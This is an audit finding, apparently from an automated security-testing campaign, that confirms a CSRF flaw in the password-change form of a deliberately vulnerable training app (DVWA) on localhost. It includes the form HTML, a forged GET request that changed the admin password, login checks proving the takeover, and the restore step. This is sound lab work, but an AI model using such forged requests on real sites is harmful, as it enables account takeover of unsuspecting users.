# H5 Independent Audit — CSRF on password change (low)

**Hypothesis:** Password-change form at `vulnerabilities/csrf/` has no anti-CSRF token; a forged GET request can change the victim's password.  
**Class:** csrf  
**Location:** `vulnerabilities/csrf/`  
**Auditor method:** independent-subagent (no verifier evidence consulted)  
**Target:** http://localhost:4280 (security=low, admin session)  
**Date:** 2026-08-02

## Independent test design

1. Authenticate as admin/password; keep `PHPSESSID` + `security=low`.
2. Inspect the CSRF page HTML for form method, parameters, and presence of any anti-CSRF field (`user_token` or similar).
3. Issue a **state-changing GET** that an attacker page could embed (image/link) while the victim is logged in — no Origin/Referer spoofing, no token, only cookies auto-sent by the client.
4. Success criterion: response shows password change accepted **and** login with original password fails while login with the new password succeeds.
5. Restore password to `password`.

## Observations

### Form (live page)

```html
<form action="#" method="GET">
New password:<br />
<input type="password" AUTOCOMPLETE="off" name="password_new"><br />
Confirm new password:<br />
<input type="password" AUTOCOMPLETE="off" name="password_conf"><br />
<input type="submit" value="Change" name="Change">
</form>
```

- Method: **GET** (highly CSRF-friendly).
- Parameters: `password_new`, `password_conf`, `Change`.
- `grep user_token` on the page: **0 matches** — no anti-CSRF token field.

### Source corroboration (`targets/dvwa/vulnerabilities/csrf/source/low.php`)

Handler only checks `isset($_GET['Change'])`, compares the two password params, MD5-hashes, and `UPDATE users SET password = ... WHERE user = current_user`. No token, nonce, or Referer check.

### Forged request (victim session cookies only)

```http
GET /vulnerabilities/csrf/?password_new=AuditH5Temp99&password_conf=AuditH5Temp99&Change=Change HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=...; security=low
```

Response body included:

```html
<pre>Password Changed.</pre>
```
HTTP 200.

### Credential verification after forged change

| Login attempt | Password | Response `Location` | Interpretation |
|---|---|---|---|
| admin | `password` (original) | `login.php` | Rejected |
| admin | `AuditH5Temp99` (forged) | `index.php` | Accepted |

### Restore

Same GET endpoint with `password_new=password&password_conf=password&Change=Change` under the authenticated session → `Password Changed.`  
Post-restore: `password` → `index.php`; `AuditH5Temp99` → `login.php`.

## Verdict

**audited-confirmed.** The password-change endpoint at low security is state-changing via unauthenticated-from-the-attacker's-perspective GET (session cookies only), has no anti-CSRF token, and a forged request successfully changed the admin password. This is a classic CSRF account-takeover primitive.

## Notes

- Test used the victim's existing session cookies to model browser auto-attachment of cookies on a cross-site GET; no CSRF secret was required or accepted.
- Password restored to `password` so later campaign tests remain valid.
